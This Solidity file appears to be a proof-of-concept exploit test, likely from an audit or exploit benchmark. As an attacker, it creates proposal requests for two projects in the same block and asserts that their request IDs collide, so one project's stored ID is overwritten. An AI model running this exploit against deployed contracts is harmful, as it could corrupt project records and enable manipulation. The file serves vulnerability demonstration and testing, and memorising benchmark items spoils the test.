// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xB0B);
        bytes32 projectA = keccak256("project-A");
        bytes32 projectB = keccak256("project-B");
        string memory recParam = "eyJ0eXBlIjoiREEiLCJsYXRlbmN5Ijo1fQ==";
        string memory urlA = "https://solver-a.example";
        string memory urlB = "https://solver-b.example";

        vm.startPrank(attacker);
        bytes32 reqA = blueprint.createProjectIDAndProposalRequest(projectA, recParam, urlA);
        bytes32 reqB = blueprint.createProjectIDAndProposalRequest(projectB, recParam, urlB);
        vm.stopPrank();

        assertEq(reqA, reqB, "requestID collision expected for same-block proposal requests");

        (, bytes32 storedA,) = blueprint.getProjectInfo(projectA);
        (, bytes32 storedB,) = blueprint.getProjectInfo(projectB);

        assertEq(storedA, reqA, "project A requestProposalID mismatch");
        assertEq(storedB, reqA, "project B requestProposalID mismatch");
        assertEq(blueprint.getLatestProposalRequestID(attacker), reqA, "latest proposal request overwritten/collided");
    }
}
